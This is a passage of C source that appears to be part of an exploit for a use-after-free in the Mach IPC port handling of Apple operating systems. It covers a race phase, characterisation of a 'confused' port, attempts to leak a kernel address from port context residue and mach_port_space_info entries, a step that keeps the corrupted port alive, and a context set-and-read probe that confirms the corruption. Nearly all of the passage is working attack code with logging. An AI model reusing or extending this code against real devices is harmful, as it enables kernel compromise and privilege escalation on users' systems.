                 race_attempts, n_overlap, n_fail, n_invalid, found_active);
        ipculog(msg);
        if (!found_active && total_inactive >= IPCUF_MAX_ACTIVE_RETRIES)
            break;
    }

    /* phase 4: characterize */
    if (g_confused_port != MACH_PORT_NULL) {
        mach_port_type_t pt = 0;
        kern_return_t kr = mach_port_type(mach_task_self(),
                                          g_confused_port, &pt);
        mach_port_urefs_t sr = 0, rr = 0;
        if (kr == KERN_SUCCESS) {
            mach_port_get_refs(mach_task_self(), g_confused_port,
                               MACH_PORT_RIGHT_SEND, &sr);
            mach_port_get_refs(mach_task_self(), g_confused_port,
                               MACH_PORT_RIGHT_RECEIVE, &rr);
        }
        mach_port_status_t st;
        memset(&st, 0, sizeof st);
        mach_msg_type_number_t cnt = MACH_PORT_RECEIVE_STATUS_COUNT;
        mach_port_get_attributes(mach_task_self(), g_confused_port,
                                 MACH_PORT_RECEIVE_STATUS,
                                 (mach_port_info_t)&st, &cnt);
        mach_port_context_t pctx = 0;
        mach_port_get_context(mach_task_self(), g_confused_port, &pctx);
        snprintf(msg, sizeof msg,
                 "corrupt: type=0x%x sr=%u rr=%u ctx=0x%llx seq=%u ms=%u ql=%u",
                 pt, sr, rr, (uint64_t)pctx,
                 st.mps_seqno, st.mps_mscount, st.mps_qlimit);
        ipculog(msg);

        /* best-effort kaddr: ip_context residue then space_info iin_object */
        uint64_t kaddr = 0;
        if (pctx != 0 && is_kernel_ptr((uint64_t)pctx)) {
            kaddr = (uint64_t)pctx;
            snprintf(msg, sizeof msg, "kaddr ip_context=0x%llx", kaddr);
            ipculog(msg);
        }
        if (kaddr == 0) {
            ipc_info_space_t si;
            memset(&si, 0, sizeof si);
            ipc_info_name_array_t na = NULL;
            mach_msg_type_number_t nc = 0;
            ipc_info_tree_name_array_t ta = NULL;
            mach_msg_type_number_t tc = 0;
            kr = mach_port_space_info(mach_task_self(), &si, &na, &nc,
                                      &ta, &tc);
            if (kr == KERN_SUCCESS && na != NULL) {
                uint32_t kptr = 0;
                for (mach_msg_type_number_t i = 0; i < nc; i++) {
                    if (na[i].iin_object == 0) continue;
                    uint64_t rec =
                        0xFFFFFFF000000000ULL | (uint64_t)na[i].iin_object;
                    if (is_kernel_ptr(rec)) kptr++;
                }
                snprintf(msg, sizeof msg,
                         "space_info entries=%u kptr_like=%u (ADDRHASH)",
                         nc, kptr);
                ipculog(msg);
                if (na) vm_deallocate(mach_task_self(),
                                      (vm_address_t)na,
                                      nc * sizeof(ipc_info_name_t));
                if (ta) vm_deallocate(mach_task_self(),
                                      (vm_address_t)ta,
                                      tc * sizeof(ipc_info_tree_name_t));
            }
        }

        /* keep the confused port alive for follow-up probes */
        mach_port_insert_right(mach_task_self(), g_confused_port,
                               g_confused_port, MACH_MSG_TYPE_MAKE_SEND);
        snprintf(msg, sizeof msg,
                 "RESULT uaf=YES port=0x%x kept send-right attempts=%u wins=%u",
                 g_confused_port, race_attempts, race_wins);
        ipculog(msg);
    } else {
        snprintf(msg, sizeof msg,
                 "RESULT no-active-port attempts=%u wins=%u inactive=%u",
                 race_attempts, race_wins, total_inactive);
        ipculog(msg);
    }

    if (!found_active) groom_cleanup(&groom);
    snprintf(g_result, sizeof g_result, "%s",
             g_logring[(g_loghead - 1 + 64) % 64]);
    return g_result;
}

/* dual-name context probe on the kept port: set+get context echo test */
const char *b27_ipcuf_probe(void) {
    static char out[512];
    out[0] = 0;
    if (g_confused_port == MACH_PORT_NULL) {
        snprintf(out, sizeof out, "no-port");
        return out;
    }
    mach_port_context_t w = 0x1122334455667788ULL, r = 0;
    kern_return_t k1 = mach_port_set_context(mach_task_self(),
                                             g_confused_port, w);
    kern_return_t k2 = mach_port_get_context(mach_task_self(),
                                             g_confused_port, &r);
    mach_port_type_t pt = 0;
    kern_return_t k3 = mach_port_type(mach_task_self(),
                                      g_confused_port, &pt);
    snprintf(out, sizeof out,
             "port=0x%x set=0x%x get=0x%x echo=%d type=0x%x",
             g_confused_port, k1, k2,
             (k2 == KERN_SUCCESS && (uint64_t)r == (uint64_t)w), pt);
    return out;
}
